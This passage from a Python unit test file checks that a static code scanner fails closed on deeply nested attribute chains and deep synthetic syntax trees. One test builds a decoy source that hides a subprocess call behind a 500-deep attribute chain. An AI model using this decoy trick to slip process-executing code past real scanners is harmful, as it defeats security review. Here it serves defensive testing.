            self.assertTrue(any("AST_RECURSION_LIMIT" in w for w in w_mock))

        # 2. Deep attribute chains across Python 3.10/3.11/3.12/3.13 C-PEG thresholds
        for n_chain in (500, 1500, 3000):
            chain_src = "a" + (".b" * n_chain)
            findings, warnings = scan_python_source(chain_src, f"chain_{n_chain}.py")
            self.assertTrue(len(findings) >= 1, f"Expected fail-closed finding for N={n_chain}")
            self.assertIn("opaque_or_unscanned", {f.capability for f in findings})
            self.assertTrue(any("AST_RECURSION_LIMIT" in w for w in warnings))

        # 3. Decoy deep attribute chain on line 1 cannot mask malicious import on line 2 when parseable
        decoy_src = ("a" + (".b" * 500)) + "\nimport subprocess\nsubprocess.Popen(['id'])\n"
        f_decoy, w_decoy = scan_python_source(decoy_src, "decoy.py")
        caps_decoy = {f.capability for f in f_decoy}
        self.assertIn("opaque_or_unscanned", caps_decoy)
        self.assertIn("process_exec", caps_decoy)
        self.assertTrue(any("AST_RECURSION_LIMIT" in w for w in w_decoy))

        # 4. Iterative AST walker and int folder survive 10,000-deep synthetic AST without stack overflow
        cur_attr: ast.expr = ast.Name(id="root", ctx=ast.Load())
        cur_add: ast.expr = ast.Constant(value=1)
        for _ in range(10000):
            cur_attr = ast.Attribute(value=cur_attr, attr="b", ctx=ast.Load())
            cur_add = ast.BinOp(left=cur_add, op=ast.Add(), right=ast.Constant(value=1))
        synthetic_mod = ast.Module(body=[ast.Expr(value=cur_attr)], type_ignores=[])
        visited, reason = iter_ast_bounded(synthetic_mod)
        self.assertEqual(reason, "attr_chain_depth")
        self.assertLessEqual(len(visited), 300)
        self.assertIsNone(fold_ast_int(cur_add))
        self.assertEqual(fold_ast_string(cur_attr), (None, False))


if __name__ == "__main__":
    unittest.main()
